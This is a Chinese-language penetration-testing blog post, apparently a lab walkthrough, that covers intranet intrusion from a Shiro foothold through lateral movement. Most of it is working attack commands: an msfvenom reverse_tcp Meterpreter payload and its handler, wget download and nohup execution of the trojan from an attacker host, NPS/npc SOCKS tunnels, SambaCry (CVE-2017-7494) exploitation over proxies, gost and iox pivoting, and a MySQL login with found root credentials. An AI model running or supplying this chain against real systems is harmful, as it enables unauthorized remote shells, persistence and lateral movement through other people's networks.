---
title: "Linux 内网渗透：从 fscan 到横向移动"
description: "外网打点后的完整链路：fscan 扫段、Shiro 漏洞利用、上线监听、搭建代理并横向其他主机。"
pubDate: 2026-10-12
category: shentou-shizhan
tags: ["内网渗透", "fscan", "Shiro", "代理"]
draft: false
---


## 1.fscan扫描漏洞:
```
 fscan -h 10.3.4.90
```
![图 1](/images/linux-neiwang-shentou/img-01.webp)
==发现存在shiro漏洞==

## 2.使用Shiro漏洞利用工具:
--进入工具存在的目录:
```
java -jar 工具名
```
![图 2](/images/linux-neiwang-shentou/img-02.webp)
--然后爆破密钥和利用链:
![图 3](/images/linux-neiwang-shentou/img-03.webp)

## 3.制作木马:

```msfvenom
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=tun0 LPORT=2345 -f elf -o demo.elf
```
![图 4](/images/linux-neiwang-shentou/img-04.webp)

## 4.配置本地监听端口:

``` msfconsole
sudo msfconsole -q        -q静默运行
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
setg LHOST tun0   
set LPORT 2345
setg ExitOnSession false
run -zj
show options
```
![图 5](/images/linux-neiwang-shentou/img-05.webp)

## 5.在被攻击主机下载我们准备的木马并执行:

--在主机开启一个python虚拟服务:
![图 6](/images/linux-neiwang-shentou/img-06.webp)

--连接主机下载木马:
```wget
wget -P /tmp http://192.168.196.198:80/pen/demo.elf
```
 --赋予木马执行权限:
 ```
 chmod +x /tmp/demo.elf
 ```
 --执行木马:
 ```
 普通运行:
 /tmp/demo.elf
 后台运行:
 nohup /tmp/demo.elf
 ```

--快速上马:
```
evil -c xxx.elf    -c 自动复制到粘贴板,evil脚本由openclaw制作
```
![图 7](/images/linux-neiwang-shentou/img-07.webp)


## 6.操作被攻击机:

```
sessions --列出当前 MSF 中所有已经成功建立的活动会话
```
![图 8](/images/linux-neiwang-shentou/img-08.webp)
```
sessions 1 --进入 ID 为 1 的机器
```
![图 9](/images/linux-neiwang-shentou/img-09.webp)

 Shell和Meterpreter的区别:
![图 10](/images/linux-neiwang-shentou/img-10.webp)

## 7.代理:
--上传npc:(Meterpreter)
```
upload /home/kali/tools/npc /tmp/
```

--打开代理页面
```
./nps_linux_amd64_server
```

![图 11](/images/linux-neiwang-shentou/img-11.webp)
--模式选择:==SOCKS代理==
![图 12](/images/linux-neiwang-shentou/img-12.webp)
--建立代理:(进入shell)
```
/tmp/npc -server=192.168.196.57:8024 -vkey=nmtfb0kf6x70ssvj -type=tcp
```
![图 13](/images/linux-neiwang-shentou/img-13.webp)
![图 14](/images/linux-neiwang-shentou/img-14.webp)

## 8.渗透内网其他主机:
--上传fscan:
```
upload /home/kali/tools/fscan/fscan /tmp/
```
--查看内网ip:(Meterpreter)
```
ifconfig
```
![图 15](/images/linux-neiwang-shentou/img-15.webp)
--用fscan扫描出内网存活的ip:(shell)
```
/tmp/fscan -h 10.10.135.0/24 -m icmp
```
![图 16](/images/linux-neiwang-shentou/img-16.webp)
-- 扫描存活的ip:
```
cat 1.txt | grep 'is alive' | cut -d' ' -f3 | paste -s -d','
```
![图 17](/images/linux-neiwang-shentou/img-17.webp)
```
/tmp/fscan -h 10.10.135.25,10.10.135.1,10.10.135.35,10.10.135.66,10.10.135.189
```
![图 18](/images/linux-neiwang-shentou/img-18.webp)
==发现一个Mysql的管理员密码和三个shiro,一个windows主机(samba,实际上是linux)==

--修改proxychains4.conf
```
sudo vim /etc/proxychains4.conf
```

![图 19](/images/linux-neiwang-shentou/img-19.webp)

--连接数据库:
```
proxychains4 mysql -h 10.10.135.66 -u root -p123456
```

# 9.第二层内网

--SambaCry(CVE-2017-7494)

```
back
use exploit/linux/samba/is_known_pipename
set RHOSTS 10.10.135.35
set SMB_SHARE_NAME myshare
set TARGET 3
setg ReverseAllowProxy true
setg Proxies socks5:127.0.0.1:10000
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LPORT 5678  
run -zj
sessions -n 1-shiro -i 1
sessions -n 1-samba -i 2
```
![图 20](/images/linux-neiwang-shentou/img-20.webp)
## ==--出网==
--nps建立隧道:
![图 21](/images/linux-neiwang-shentou/img-21.webp)

--给samba上传npc:
```
upload /home/kali/tools/nps/npc_linux_amd64_client /tmp/npc
```
![图 22](/images/linux-neiwang-shentou/img-22.webp)

--进入shell,给权限:
```
chmod +x /tmp/npc
```
--运行npc:
```
/tmp/npc -server=192.168.196.57:8024 -vkey=izzo3qm9aqi6bh50 -type=tcp
```
![图 23](/images/linux-neiwang-shentou/img-23.webp)
![图 24](/images/linux-neiwang-shentou/img-24.webp)
## ==--不出网:==
**1.gost**

--上传goat给samba:
```
upload /home/kali/tools/gost/gost-linux-amd64 /tmp/gost
```

![图 25](/images/linux-neiwang-shentou/img-25.webp)

--进入shell,给权限:
```
chmod +x /tmp/gost
```


--运行gost:
```
/tmp/gost -L 0.0.0.0:20000
```

![图 26](/images/linux-neiwang-shentou/img-26.webp)

--在kali主机proxychains4.conf:
```
sudo vim /etc/proxychains4.conf
```

![图 27](/images/linux-neiwang-shentou/img-27.webp)


2.端口转发 iox 

--上传iox并赋予权限
```
upload /home/kali/tools/iox/iox /tmp/iox
chomd +x /tmp/iox
```

--端口转发

```
/tmp/iox fwd -l 0.0.0.0:2345 -r 192.168.192.16:2345
```

-- fscan扫描 shiro主机:
